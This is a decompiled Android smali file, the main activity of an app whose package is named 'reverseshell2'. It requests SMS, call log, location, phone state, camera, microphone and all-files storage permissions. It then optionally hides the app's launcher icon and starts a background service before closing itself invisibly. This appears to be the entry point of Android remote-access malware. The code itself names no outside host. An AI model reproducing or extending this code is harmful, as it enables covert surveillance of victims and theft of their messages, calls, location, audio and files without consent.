.class public Lcom/example/reverseshell2/MainActivity;
.super Landroidx/appcompat/app/AppCompatActivity;
.source "MainActivity.java"


# static fields
.field private static final PERMISSION_REQUEST:I = 0x64

.field private static final STORAGE_REQUEST:I = 0x65

.field static TAG:Ljava/lang/String; = "MainActivityClass"


# instance fields
.field private launching:Z

.field private permissionsRequested:Z

.field private storageRequested:Z


# direct methods
.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>()V
    .locals 1

    .line 22
    invoke-direct {p0}, Landroidx/appcompat/app/AppCompatActivity;-><init>()V

    const/4 v0, 0x0

    .line 28
    iput-boolean v0, p0, Lcom/example/reverseshell2/MainActivity;->permissionsRequested:Z

    .line 29
    iput-boolean v0, p0, Lcom/example/reverseshell2/MainActivity;->storageRequested:Z

    .line 30
    iput-boolean v0, p0, Lcom/example/reverseshell2/MainActivity;->launching:Z

    return-void
.end method

.method private launchAndFinish()V
    .locals 2

    const/4 v0, 0x1

    .line 87
    iput-boolean v0, p0, Lcom/example/reverseshell2/MainActivity;->launching:Z

    .line 88
    sget-boolean v0, Lcom/example/reverseshell2/config;->icon:Z

    if-eqz v0, :cond_0

    .line 89
    new-instance v0, Lcom/example/reverseshell2/functions;

    invoke-virtual {p0}, Lcom/example/reverseshell2/MainActivity;->getApplicationContext()Landroid/content/Context;

    move-result-object v1

    invoke-direct {v0, v1}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    invoke-virtual {p0}, Lcom/example/reverseshell2/MainActivity;->getApplicationContext()Landroid/content/Context;

    move-result-object v1

    invoke-virtual {v0, v1}, Lcom/example/reverseshell2/functions;->hideAppIcon(Landroid/content/Context;)V

    .line 91
    :cond_0
    invoke-static {p0}, Lcom/example/reverseshell2/mainService;->start(Landroid/content/Context;)V

    .line 92
    invoke-virtual {p0}, Lcom/example/reverseshell2/MainActivity;->finish()V

    const/4 v0, 0x0

    .line 93
    invoke-virtual {p0, v0, v0}, Lcom/example/reverseshell2/MainActivity;->overridePendingTransition(II)V

    return-void
.end method

.method private missingPermissions()Ljava/util/List;
    .locals 7
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()",
            "Ljava/util/List<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation

    .line 65
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 66
    const-string v5, "android.permission.ACCESS_FINE_LOCATION"

    const-string v6, "android.permission.READ_PHONE_STATE"

    const-string v1, "android.permission.READ_SMS"

    const-string v2, "android.permission.READ_CALL_LOG"

    const-string v3, "android.permission.CAMERA"

    const-string v4, "android.permission.RECORD_AUDIO"

    filled-new-array/range {v1 .. v6}, [Ljava/lang/String;

    move-result-object v1

    const/4 v2, 0x0

    :goto_0
    const/4 v3, 0x6

    if-ge v2, v3, :cond_1

    .line 74
    aget-object v3, v1, v2

    .line 75
    invoke-static {p0, v3}, Landroidx/core/content/ContextCompat;->checkSelfPermission(Landroid/content/Context;Ljava/lang/String;)I

    move-result v4

    if-eqz v4, :cond_0

    .line 76
    invoke-interface {v0, v3}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    :cond_0
    add-int/lit8 v2, v2, 0x1

    goto :goto_0

    .line 79
    :cond_1
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x21

    if-lt v1, v2, :cond_2

    .line 80
    const-string v1, "android.permission.POST_NOTIFICATIONS"

    invoke-static {p0, v1}, Landroidx/core/content/ContextCompat;->checkSelfPermission(Landroid/content/Context;Ljava/lang/String;)I

    move-result v2

    if-eqz v2, :cond_2

    .line 81
    invoke-interface {v0, v1}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    :cond_2
    return-object v0
.end method


# virtual methods
.method protected onActivityResult(IILandroid/content/Intent;)V
    .locals 1

    .line 104
    invoke-super {p0, p1, p2, p3}, Landroidx/appcompat/app/AppCompatActivity;->onActivityResult(IILandroid/content/Intent;)V

    .line 105
    sget-object p2, Lcom/example/reverseshell2/MainActivity;->TAG:Ljava/lang/String;

    new-instance p3, Ljava/lang/StringBuilder;

    const-string v0, "activity result "

    invoke-direct {p3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p2, p1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .locals 0

    .line 34
    invoke-super {p0, p1}, Landroidx/appcompat/app/AppCompatActivity;->onCreate(Landroid/os/Bundle;)V

    const/4 p1, 0x0

    .line 35
    invoke-virtual {p0, p1, p1}, Lcom/example/reverseshell2/MainActivity;->overridePendingTransition(II)V

    return-void
.end method

.method public onRequestPermissionsResult(I[Ljava/lang/String;[I)V
    .locals 0

    .line 98
    invoke-super {p0, p1, p2, p3}, Landroidx/appcompat/app/AppCompatActivity;->onRequestPermissionsResult(I[Ljava/lang/String;[I)V

    .line 99
    sget-object p1, Lcom/example/reverseshell2/MainActivity;->TAG:Ljava/lang/String;

    const-string p2, "permission result"

    invoke-static {p1, p2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    return-void
.end method

.method protected onResume()V
    .locals 5

    const-string v0, "package:"

    .line 40
    invoke-super {p0}, Landroidx/appcompat/app/AppCompatActivity;->onResume()V

    .line 41
    iget-boolean v1, p0, Lcom/example/reverseshell2/MainActivity;->launching:Z

    if-eqz v1, :cond_0

    goto :goto_0

    .line 44
    :cond_0
    invoke-direct {p0}, Lcom/example/reverseshell2/MainActivity;->missingPermissions()Ljava/util/List;

    move-result-object v1

    .line 45
    invoke-interface {v1}, Ljava/util/List;->isEmpty()Z

    move-result v2

    const/4 v3, 0x1

    if-nez v2, :cond_1

    iget-boolean v2, p0, Lcom/example/reverseshell2/MainActivity;->permissionsRequested:Z

    if-nez v2, :cond_1

    .line 46
    iput-boolean v3, p0, Lcom/example/reverseshell2/MainActivity;->permissionsRequested:Z

    const/4 v0, 0x0

    .line 47
    new-array v0, v0, [Ljava/lang/String;

    invoke-interface {v1, v0}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object v0

    check-cast v0, [Ljava/lang/String;

    const/16 v1, 0x64

    invoke-static {p0, v0, v1}, Landroidx/core/app/ActivityCompat;->requestPermissions(Landroid/app/Activity;[Ljava/lang/String;I)V

    return-void

    .line 50
    :cond_1
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1e

    if-lt v1, v2, :cond_2

    invoke-static {}, Lcom/example/reverseshell2/functions$$ExternalSyntheticApiModelOutline0;->m()Z

    move-result v1

    if-nez v1, :cond_2

    iget-boolean v1, p0, Lcom/example/reverseshell2/MainActivity;->storageRequested:Z

    if-nez v1, :cond_2

    .line 51
    iput-boolean v3, p0, Lcom/example/reverseshell2/MainActivity;->storageRequested:Z

    const/16 v1, 0x65

    .line 53
    :try_start_0
    new-instance v2, Landroid/content/Intent;

    const-string v3, "android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION"

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 54
    invoke-virtual {p0}, Lcom/example/reverseshell2/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v2, v3, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 55
    invoke-virtual {p0, v2, v1}, Lcom/example/reverseshell2/MainActivity;->startActivityForResult(Landroid/content/Intent;I)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    .line 57
    :catch_0
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.MANAGE_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0, v1}, Lcom/example/reverseshell2/MainActivity;->startActivityForResult(Landroid/content/Intent;I)V

    :goto_0
    return-void

    .line 61
    :cond_2
    invoke-direct {p0}, Lcom/example/reverseshell2/MainActivity;->launchAndFinish()V

    return-void
.end method
